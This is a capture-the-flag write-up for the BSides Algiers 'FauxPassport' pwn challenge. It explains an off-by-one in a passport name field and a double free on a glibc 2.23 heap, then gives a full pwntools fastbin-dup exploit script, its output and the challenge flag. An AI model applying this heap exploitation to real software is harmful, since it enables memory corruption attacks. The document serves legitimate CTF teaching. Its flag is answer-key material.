# FauxPassport — pwn (dynamic)

- **ID:** 56
- **Category:** pwn
- **Type:** dynamic
- **Service:** `nc pwn-fauxpassport.challenges.bsides.shellmates.club 11405`
- **Files provided:** `FauxPassport.zip` (`main.c`, the `chall` binary, `libc.so.6`, `ld-linux-x86-64.so.2`)

> Welcome to the Algerian borders!
> I was about to pass, but the security stopped me: "Not so **FAST**!"
> Can you get cleared?

The service behaves like a customs desk. You can sign your passport (enter a name), display it, declare a bag (allocate a buffer and write into it), drop a bag (`free`), or try to cross the border to read `flag.txt`. The `main.c` source is provided along with the libc and the loader, so we know right away we will be working on a **glibc 2.23** heap (Ubuntu 16.04). The capitalized word **FAST** in the prompt clearly points at *fastbins*.

## The customs desk and its passport in .bss

The binary is not PIE and we have its structure from the source. The global structures are declared like this:

```c
#define MAX_BAGS 16
#define MAX_SIZE 0x70

char  *bags[MAX_BAGS];     // 0x602140
size_t sizes[MAX_BAGS];    // 0x6020a0

struct {
    char name[8];          // 0x602120
    unsigned long stamp;   // 0x602128
    char destination[8];   // 0x602130
    unsigned long cleared; // 0x602138
} __attribute__((aligned(16))) passport;
```

The addresses come from the binary symbols, and their ordering is interesting:

```text
00000000006020a0 B sizes
0000000000602120 B passport
0000000000602140 B bags
```

The passport sits immediately before the `bags` array, and its fields are contiguous:

| Offset | Address    | Field         |
|--------|------------|---------------|
| +0x00  | `0x602120` | `name[8]`     |
| +0x08  | `0x602128` | `stamp`       |
| +0x10  | `0x602130` | `destination` |
| +0x18  | `0x602138` | `cleared`     |

For the border to open, `passport.cleared` must equal `0x1337`:

```c
if (passport.cleared != 0x1337) {
    puts("[-] Not cleared. Back of the queue.");
    return;
}
```

## One byte too many in sign_passport()

The function that fills in the name contains a slightly too generous loop:

```c
for (int i = 0; i <= 8; i++) {
    if (read(0, &passport.name[i], 1) != 1) break;
    if (passport.name[i] == '\n') {
        passport.name[i] = 0;
        break;
    }
}
```

The condition goes up to `i = 8` inclusive, while `name` is only 8 bytes (indices `0..7`). The ninth byte that gets read therefore lands in `passport.stamp`, the next field. Since `stamp` starts at zero, we can set its least significant byte to any value we like, provided we do not send a newline before it. A single byte is enough to turn it into `0x71`, and we will see why that `0x71` is exactly what we need.

## A fastbin that forgets to reset the pointer

The second weakness is in `drop_bag()`:

```c
void drop_bag() {
    unsigned long idx = get_idx();
    free(bags[idx]);
    puts("[+] Bag dropped.");
}
```

After the `free`, `bags[idx]` is not set back to `NULL`. We can therefore free the same pointer twice, or reuse an already freed pointer. And the bundled libc is old, which makes this very permissive: no tcache (introduced in 2.26), no safe-linking (introduced in 2.32), and the fastbin double-free check only inspects the current head of the list (`if (old == p) error`). The classic **A, B, A** sequence goes through without complaint, because B is at the head between the two frees of A.

## Forging a fake chunk inside the passport

The goal is to get a `malloc()` to return a pointer inside the passport, then write to it through `declare_bag()` to store `0x1337` in `cleared`. The allocation logic is:

```c
unsigned long size = read_num();
if (size == 0 || size > MAX_SIZE) return;   // MAX_SIZE = 0x70
bags[idx] = malloc(size);
sizes[idx] = size;
read(0, bags[idx], size);
```

We pick a request of `0x60` bytes: glibc adds a `0x10` header and aligns, producing a chunk of size **0x70** (fastbin index 5). The `size` field of a chunk that size must be `0x71` (size `0x70` plus the `PREV_INUSE` bit). Now look at the memory at address `0x602120` (the start of `passport`):

- `0x602120`: `prev_size`, overlapping the 8 bytes of `name` (their value does not matter);
- `0x602128`: `size`, overlapping `stamp`, which we just set to **0x71** thanks to the `sign_passport()` off-by-one.

We thus have a **valid fake chunk header** at `0x602120`. If the fastbin points to that address, the next `malloc(0x60)` checks that `chunksize(fake) == 0x70` (yes, `stamp == 0x71`) and returns `fake + 0x10 = 0x602130`, i.e. `passport.destination`. Writing to that buffer writes the first 8 bytes into `destination`, then the next 8 into `cleared`: we just have to put `0x1337` there.

## A, B, A to poison the fastbin

With two chunks A (bag 0) and B (bag 1) of size 0x70, the double free unfolds as follows:

```text
free(A) : fastbin = A
free(B) : fastbin = B -> A
free(A) : fastbin = A -> B -> A   (the check only looks at the head: B != A)
```

Then we chain the `0x60` allocations:

1. `malloc(0x60)` returns **A**. The list head becomes **B**. We write A's `fd` field = `0x602120` (the fake chunk).
2. `malloc(0x60)` returns **B**. The list head becomes A.
3. `malloc(0x60)` returns **A**. The list head becomes A->fd = `0x602120`.
4. `malloc(0x60)` returns the fake chunk `0x602130`. We write `destination` and then `cleared = 0x1337`.

All that remains is to choose option 5 to cross the border.

## The full exploit script

The `challenges/pwn/fauxpassport/solve.py` script chains all these steps, either locally or against the remote service:

```python
#!/usr/bin/env python3
"""
Exploit FauxPassport (pwn, BSides Algiers 2k26) — glibc 2.23 fastbin dup.

Usage:
  python3 solve.py local
  python3 solve.py pwn-fauxpassport.challenges.bsides.shellmates.club:11405
"""
from pwn import *
import sys, os

context.arch = 'amd64'
context.log_level = 'info'


def start(target):
    if target == 'local':
        here = os.path.dirname(os.path.abspath(__file__))
        # Le dossier extrait de l'archive s'appelle FauxPassport/
        for d in (os.path.join(here, 'FauxPassport'), here):
            if os.path.exists(os.path.join(d, 'chall')):
                return process(['./chall'], cwd=d)
        raise SystemExit('binaire chall introuvable en local')
    host, port = target.rsplit(':', 1)
    return remote(host, int(port))


def declare(p, idx, size, data):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'Index: ', str(idx).encode())
    p.sendlineafter(b'Size: ', str(size).encode())
    p.sendafter(b'Contents: ', data)
    p.recvuntil(b'declared.\n')


def drop(p, idx):
    p.sendlineafter(b'> ', b'4')
    p.sendlineafter(b'Index: ', str(idx).encode())
    p.recvuntil(b'Bag dropped.\n')


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else 'local'
    p = start(target)

    # 1) Deux chunks de taille 0x70 (demande 0x60) pour le fastbin.
    declare(p, 0, 0x60, b'A' * 0x60)
    declare(p, 1, 0x60, b'B' * 0x60)

    # 2) Double free A, B, A : la glibc 2.23 ne vérifie que le sommet de la
    #    fastbin (pas de tcache, pas de safe-linking).
    drop(p, 0)
    drop(p, 1)
    drop(p, 0)

    # 3) Débordement d'un octet de sign_passport() : name[8] écrase le premier
    #    octet de stamp. On met 0x71 pour fabriquer un faux en-tête de chunk
    #    à l'adresse 0x602120 (size = 0x71).
    p.sendlineafter(b'> ', b'1')
    p.sendafter(b'Name: ', b'A' * 8 + b'\x71')
    p.recvuntil(b'Signed.\n')

    # 4) Fastbin dup vers 0x602120 (passport - 0x10).
    #    -> malloc #1 renvoie A, on empoisonne A->fd = 0x602120.
    declare(p, 0, 0x60, p64(0x602120) + b'\x00' * (0x60 - 8))
    #    -> malloc #2 renvoie B.
    declare(p, 1, 0x60, b'C' * 0x60)
    #    -> malloc #3 renvoie A, la fastbin pointe maintenant sur 0x602120.
    declare(p, 2, 0x60, b'D' * 0x60)
    #    -> malloc #4 renvoie 0x602130 (passport.destination).
    #       On écrit 8 octets de destination puis cleared = 0x1337.
    payload = b'DZ\x00\x00\x00\x00\x00\x00' + p64(0x1337) + b'\x00' * (0x60 - 16)
    declare(p, 3, 0x60, payload)

    # 5) Traversée de la frontière.
    p.sendlineafter(b'> ', b'5')
    p.recvuntil(b'Welcome to Algeria! ')
    flag = p.recvline().strip()
    print(flag.decode(errors='replace'))
    p.close()


if __name__ == '__main__':
    main()
```

A few of the chosen values deserve a word of explanation, because they are what makes the exploit succeed or fail. `stamp` must be `0x71`, not `0x70`: the least significant `PREV_INUSE` bit must be set in an allocated chunk's `size` field. The requested size must be `0x60`, not `0x70`: a request of `0x70` would yield a chunk of `0x80`, and the fastbin size check would fail against a fake chunk of `0x70`. There must be no newline among the 9 name bytes, otherwise `sign_passport()` stops before writing to `stamp`. Finally, after the fourth `malloc`, writing `0x60` bytes spills over into the `bags` array right after `passport`: that does not matter because we immediately move on to option 5 without reusing any bag. With a modern glibc (tcache + safe-linking) this technique would not work as is; here the bundled libc is indeed `GNU C Library (Ubuntu GLIBC 2.23-0ubuntu11.3)`.

Tested locally with a dummy `flag.txt` and then against the remote service, the script prints:

```text
$ python3 solve.py pwn-fauxpassport.challenges.bsides.shellmates.club:11405
[+] Opening connection to pwn-fauxpassport... on port 11405: Done
shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}
```

## The flag

```text
shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}
```
